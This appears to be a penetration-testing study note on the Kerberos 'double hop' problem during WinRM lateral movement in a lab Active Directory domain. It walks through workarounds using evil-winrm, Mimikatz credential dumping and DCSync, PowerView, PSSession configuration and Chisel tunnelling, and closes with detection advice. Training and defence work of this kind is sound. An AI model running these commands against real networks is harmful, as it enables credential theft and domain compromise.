---
tags:
  - cpts
  - active-directory
  - double-hop
  - kerberos
  - lateral-movement
  - winrm
date: "2026-08-14"
status: complete
difficulty: advanced
---

# 🎭 Kerberos "Double Hop" Problem

> [!ABSTRACT] Overview
> The **Kerberos "Double Hop" Problem** is a critical authentication limitation that occurs when attempting to use Kerberos authentication across two or more network hops. This problem frequently arises during lateral movement operations, particularly when using **WinRM/PowerShell remoting**, and can significantly impact penetration testing and red team operations. Understanding and overcoming this limitation is essential for successful Active Directory exploitation and lateral movement.

> [!INFO] Attack Chain Context
> **Complete Active Directory Compromise Timeline:**
> ```text
> Privileged Access → Double Hop Problem → Lateral Movement Solutions → Infrastructure Control
>  (WinRM Access)     (Authentication)      (Credential Workarounds)     (Domain Domination)
> ```
> 
> **Prerequisites from Previous Modules:**
> - **Privileged access achieved:** WinRM/PSRemote rights discovered via BloodHound.
> - **Valid domain credentials:** Obtained through various attack vectors.
> - **Remote access established:** Initial connection to target hosts.
> - **Multi-hop requirements:** Need to access additional resources from compromised hosts.

---

## 🧠 Technical Fundamentals

> [!INFO] Kerberos vs. NTLM Authentication
> **Kerberos Ticket-Based Authentication:**
> - **Tickets are NOT passwords:** Signed pieces of data from KDC stating resource access rights.
> - **Resource-specific:** Each ticket grants access to a specific resource/service.
> - **Non-transferable:** Tickets cannot be reused for different services without proper delegation.
> - **Time-limited:** Tickets have expiration times and renewal periods.
> - **Delegation-dependent:** Require specific delegation configurations for multi-hop scenarios.
> 
> **NTLM Hash-Based Authentication:**
> - **Hash storage:** NTLM hash stored in session memory after interactive authentication.
> - **Reusable:** Hash can be used for subsequent authentication attempts.
> - **Session-persistent:** Available for duration of user session.
> - **Multi-hop capable:** Can authenticate to multiple resources without additional configuration.

> [!ATTENTION] The Core Problem Explained
> **What Happens During Kerberos Authentication:**
> 1. **Initial Authentication:** User authenticates to KDC, receives TGT (Ticket Granting Ticket).
> 2. **Service Request:** User requests TGS (Ticket Granting Service) ticket for specific service.
> 3. **Service Access:** TGS ticket sent to target service for authentication.
> 4. **Session Establishment:** Service validates ticket and grants access.
> 
> **Why the Double Hop Fails:**
> ```text
> Attack Host → Target Host A → Target Host B
>      ↓              ↓             ↓
>   Password      TGS Ticket    NO CREDENTIALS
>   Available     Available     (TGT not sent)
> ```
> 
> **Critical Issue:** When connecting via WinRM/PowerShell remoting (Network Logon Type 3):
> - **TGS ticket sent:** Allows access to the immediate target (Host A).
> - **TGT ticket NOT sent:** Cannot request new TGS tickets for additional resources (Host B).
> - **No credential caching:** Password/hash not stored in remote session memory (LSASS).
> - **Authentication failure:** Subsequent resource access (like querying the DC) is denied.

---

## 🔍 Practical Demonstration

> [!CHECK] Scenario Setup
> - **Attack Host:** Parrot/Kali Linux (domain-external) or Windows Attack Box.
> - **Target Host A:** DEV01 (domain-joined, WinRM accessible).
> - **Target Host B:** DC01 (Domain Controller, PowerView target).
> - **Credentials:** `INLANEFREIGHT\backupadm` with Remote Management Users group membership.

### 1. WinRM Connection & Credential Analysis

> [!EXAMPLE] Establishing Connection & Mimikatz Analysis
> ```powershell
> # Connect via WinRM from Windows host
> Enter-PSSession -ComputerName DEV01 -Credential INLANEFREIGHT\backupadm
> 
> # Or via Evil-WinRM from Linux
> evil-winrm -i 172.16.8.50 -u backupadm -p '!qazXSW@'
> ```
> 
> ```powershell
> # From within WinRM session on DEV01
> cd 'C:\Users\Public\'
> .\mimikatz "privilege::debug" "sekurlsa::logonpasswords" exit
> ```

> [!QUOTE] Critical Observation: Mimikatz Output
> Mimikatz output shows **NO credentials** (no NTLM hash or cleartext password) for the `backupadm` user in the remote session because it was a Network Logon (Type 3), not an Interactive Logon (Type 2).
> ```text
> Authentication Id : 0 ; 1284107 (00000000:0013980b)
> Session           : Interactive from 1
> User Name         : srvadmin
> Domain            : INLANEFREIGHT
>         msv :
>          * Username : srvadmin
>          * NTLM     : cf3a5525ee9414229e66279623ed5c58
>         kerberos :
>          * Username : srvadmin
>          * Password : (null)
> ```

### 2. Ticket Analysis & PowerView Failure

> [!EXAMPLE] Checking Cached Tickets
> ```powershell
> klist
> ```
> **Output:** Shows only the local HTTP/WinRM service ticket. **No TGT is present.**

> [!EXAMPLE] PowerView Failure Demonstration
> ```powershell
> # Import PowerView module
> import-module .\PowerView.ps1
> 
> # Attempt domain enumeration (FAILS)
> get-domainuser -spn
> ```
> 
> **Error Output:**
> ```text
> Exception calling "FindAll" with "0" argument(s): "An operations error occurred."
> At C:\Users\backupadm\Documents\PowerView.ps1:5253 char:20
> +             else { $Results = $UserSearcher.FindAll() }
> ```

---

## 🛠️ Workaround Solutions

### 🔧 Workaround #1: PSCredential Object Method

> [!INFO] Applicable Scenarios
> - **Evil-WinRM sessions:** Works perfectly with Linux attack hosts.
> - **Non-interactive sessions:** No GUI access required.
> - **Command-by-command basis:** Credentials passed with each PowerView command.

> [!EXAMPLE] Implementation Steps
> **1. Establish WinRM Session (Linux):**
> ```bash
> evil-winrm -i 172.16.8.50 -u backupadm -p '!qazXSW@'
> ```
> 
> **2. Create PSCredential Object (Inside Evil-WinRM):**
> ```powershell
> $SecPassword = ConvertTo-SecureString '!qazXSW@' -AsPlainText -Force
> $Cred = New-Object System.Management.Automation.PSCredential('INLANEFREIGHT\backupadm', $SecPassword)
> ```
> 
> **3. Execute Commands with Credentials:**
> ```powershell
> import-module .\PowerView.ps1
> 
> # Successful domain enumeration with credential object
> get-domainuser -spn -credential $Cred | select samaccountname
> ```

> [!CHECK] Pros & Cons of PSCredential Method
> **Advantages:**
> - ✅ Works with Evil-WinRM (Perfect for Linux-based attack hosts).
> - ✅ No GUI required.
> - ✅ Immediate solution (no service restarts).
> 
> **Limitations:**
> - ❌ Command-by-command (must specify `-Credential $Cred` every time).
> - ❌ Tool compatibility (some tools don't support the `-Credential` parameter).

### 🔧 Workaround #2: Register PSSession Configuration Method

> [!INFO] Applicable Scenarios
> - **GUI access available:** RDP or physical console access to Windows host.
> - **Administrative privileges:** Ability to register PSSession configurations.
> - **Persistent sessions:** Long-term enumeration without repeated credential passing.

> [!EXAMPLE] Implementation Steps
> **1. Initial WinRM Connection & Verify Problem:**
> ```powershell
> Enter-PSSession -ComputerName ACADEMY-AEN-DEV01.INLANEFREIGHT.LOCAL -Credential inlanefreight\backupadm
> klist # Shows only HTTP service ticket, no TGT
> Exit-PSSession
> ```
> 
> **2. Register New PSSession Configuration:**
> ```powershell
> # Register new session configuration with RunAs credentials
> Register-PSSessionConfiguration -Name backupadmsess -RunAsCredential inlanefreight\backupadm
> ```
> 
> **3. Restart WinRM & Reconnect:**
> ```powershell
> Restart-Service WinRM
> 
> # Establish new session with registered configuration
> Enter-PSSession -ComputerName DEV01 -Credential INLANEFREIGHT\backupadm -ConfigurationName backupadmsess
> ```
> 
> **4. Verify Ticket Availability & Enumerate:**
> ```powershell
> klist # Now shows the TGT (krbtgt/INLANEFREIGHT.LOCAL)!
> 
> Import-Module .\PowerView.ps1
> get-domainuser -spn | select samaccountname # Works without passing creds!
> ```

> [!CHECK] Pros & Cons of PSSession Configuration Method
> **Advantages:**
> - ✅ Persistent solution (no need to pass credentials repeatedly).
> - ✅ Tool compatibility (works with all PowerShell tools/modules).
> - ✅ Native authentication (proper Kerberos TGT caching).
> 
> **Limitations:**
> - ❌ GUI/Admin requirement (cannot be used easily via Evil-WinRM).
> - ❌ Service restart required (WinRM restart drops current sessions).
> - ❌ Noisy (creates new WinRM endpoints and restarts services).

---

## 🎯 Attack Scenarios and Use Cases

> [!ATTENTION] Common Double Hop Scenarios
> **Scenario 1: Linux Attack Host → Windows Target → Domain Controller**
> `Parrot Linux → DEV01 (WinRM) → DC01 (PowerView/BloodHound)`
> *Solution:* PSCredential Object method via Evil-WinRM.
> 
> **Scenario 2: Windows Attack Host → Jump Host → Internal Servers**
> `Windows Attack Box → Jump Server (RDP/PSSession) → File Servers/SQL Servers`
> *Solution:* PSSession Configuration or PSCredential Object method.

> [!CHECK] Real-World Impact Examples (Commands that fail without workarounds)
> - **PowerView:** `Get-DomainUser -SPN`, `Find-LocalAdminAccess`, `Get-DomainTrust`
> - **BloodHound:** `.\SharpHound.exe -c All`
> - **Mimikatz:** `.\mimikatz "lsadump::dcsync /user:krbtgt" exit`

---

## 🔍 Technical Deep Dive: Delegation Exceptions

> [!INFO] Unconstrained Delegation
> If **unconstrained delegation** is enabled on a server, the Double Hop problem **does not occur**.
> - **TGT ticket forwarded:** User's TGT sent along with TGS request.
> - **Credential caching:** Target server caches user's TGT in LSASS.
> - **Impersonation capability:** Server can request TGS tickets on user's behalf.
> - **Attack opportunity:** Unconstrained delegation servers are **high-value targets** (PrinterBug / PetitPotam coercion).
> 
> ```powershell
> # Identify Unconstrained Delegation
> Get-DomainComputer -Unconstrained | select name
> Get-ADComputer -Filter {TrustedForDelegation -eq $true} -Properties TrustedForDelegation
> ```

> [!INFO] Constrained & Resource-Based Delegation
> - **Constrained Delegation:** Limited scope to specific services (S4U2Self/S4U2Proxy).
> - **Resource-Based Constrained Delegation (RBCD):** Target-controlled delegation configured on the target resource object itself. Can be abused if the attacker has `GenericWrite` over the target computer object.

---

## 🔐 Alternative Solutions

> [!EXAMPLE] CredSSP (Credential Security Support Provider)
> ```powershell
> # Enable CredSSP on client and server
> Enable-WSManCredSSP -Role Client -DelegateComputer "target-server"
> Enable-WSManCredSSP -Role Server
> 
> # Connect using CredSSP
> Enter-PSSession -ComputerName "target" -Credential $cred -Authentication CredSSP
> ```
> *⚠️ Security Risk:* Sends cleartext credentials to the remote server. Highly detectable and dangerous in production.

> [!EXAMPLE] Port Forwarding & Tunnels
> Bypass the double hop by tunneling traffic directly from your attack host to the DC.
> ```bash
> # Forward LDAP through SSH/WinRM tunnel
> ssh -L 389:target-dc:389 user@jump-host
> 
> # Use Chisel for SOCKS proxy
> ./chisel server -p 8080 --reverse
> ./chisel client target-ip:8080 R:1080:socks
> ```

---

## 🛡️ Detection and Defensive Measures

> [!CHECK] Monitoring & Logging
> **PSSession Configuration Detection:**
> - Monitor `Get-PSSessionConfiguration` changes.
> - Event IDs: **4103/4104** (Script Block Logging), **400-403** (WinRM events).
> 
> **CredSSP Usage Detection:**
> - Monitor `HKLM:\SOFTWARE\Policies\Microsoft\Windows\CredentialsDelegation`.
> - Event ID **4648** (Logon with explicit credentials).
> 
> **Network Monitoring:**
> - Monitor Port **5985/5986** (WinRM).
> - Analyze SOAP XML payloads for suspicious command execution.
> - Look for unusual Kerberos TGS-REQ patterns originating from non-DC hosts.

---

## 🚀 Advanced Attack Chains & Automation

> [!EXAMPLE] Automated Workaround Implementation (PowerShell)
> ```powershell
> function Invoke-DoubleHopWorkaround {
>     param(
>         [string]$ComputerName,
>         [PSCredential]$Credential,
>         [string]$Command
>     )
>     
>     $SecPassword = ConvertTo-SecureString $Credential.GetNetworkCredential().Password -AsPlainText -Force
>     $Cred = New-Object System.Management.Automation.PSCredential($Credential.UserName, $SecPassword)
>     
>     Invoke-Command -ComputerName $ComputerName -Credential $Credential -ScriptBlock {
>         param($Cred, $Cmd)
>         Invoke-Expression "$Cmd -Credential `$Cred"
>     } -ArgumentList $Cred, $Command
> }
> ```

---

## 📊 Key Takeaways

> [!TLDR] Summary of Mastery
> **Technical Understanding:**
> 1. **Kerberos vs. NTLM:** Fundamental difference in credential handling (Tickets vs Hashes).
> 2. **Ticket mechanics:** TGT vs. TGS ticket usage and limitations in Network Logons (Type 3).
> 3. **Authentication delegation:** Constrained, unconstrained, and resource-based delegation exceptions.
> 
> **Practical Solutions:**
> 4. **PSCredential Object:** Universal solution for Evil-WinRM and command-line scenarios.
> 5. **PSSession Configuration:** Persistent solution for GUI-accessible Windows hosts.
> 6. **Alternative methods:** CredSSP, port forwarding, and process injection techniques.
> 
> **Operational Considerations:**
> - **Attack platform:** Linux (Evil-WinRM) vs. Windows (Enter-PSSession) dictates your workaround.
> - **Detection risk:** Registering PSSession configs and restarting WinRM is noisy; PSCredential passing is stealthier.
> 
> **🔑 Final Thought:** Complete mastery of the Kerberos "Double Hop" Problem - from technical understanding through practical workarounds to advanced attack chains - represents essential Active Directory lateral movement expertise for enterprise penetration testing!